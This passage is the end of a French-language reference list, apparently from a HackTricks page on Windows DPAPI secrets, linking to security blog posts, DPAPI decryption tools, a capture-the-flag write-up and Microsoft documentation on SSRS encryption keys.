- [5] [Améliorer la sécurité des cookies Chrome sous Windows](https://security.googleblog.com/2024/07/improving-security-of-chrome-cookies-on.html)
- [6] [EntropyCapture : extraction simple de l’entropie facultative de DPAPI](https://specterops.io/blog/2022/05/18/entropycapture-simple-extraction-of-dpapi-optional-entropy/)
- [7] [Notes de version de hashcat v6.2.6](https://github.com/Hashcat/Hashcat/releases/tag/v6.2.6)
- [8] [DPAPISnoop – dépôt GitHub](https://github.com/Leftp/DPAPISnoop)
- [9] [DonPAPI 2.0.1 – page du projet PyPI](https://pypi.org/project/donpapi/2.0.0/)
- [10] [Impacket – dpapi.py](https://github.com/fortra/impacket)
- [11] [HTB Puppy : abus des ACL AD, cassage d’Argon2 de KeePassXC et déchiffrement DPAPI pour obtenir les droits d’administrateur du contrôleur de domaine](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [12] [GhostPack SharpDPAPI/SharpChrome – Utilisation et options](https://github.com/GhostPack/SharpDPAPI)
- [13] [CyberStrikeAI sur le terrain : l’utilisation de l’IA dans des attaques réelles contre des organisations](https://securelist.com/tr/cyberstrikeai-attacks/121715)
- [14] [Microsoft Learn - Stocker des données chiffrées de serveur de rapports](https://learn.microsoft.com/en-us/sql/reporting-services/install-windows/ssrs-encryption-keys-store-encrypted-report-server-data?view=sql-server-ver16)
- [15] [Microsoft Learn - Fichier de configuration RSReportServer.config](https://learn.microsoft.com/en-us/sql/reporting-services/report-server/rsreportserver-config-configuration-file?view=sql-server-ver17)

{{#include ../../banners/hacktricks-training.md}}
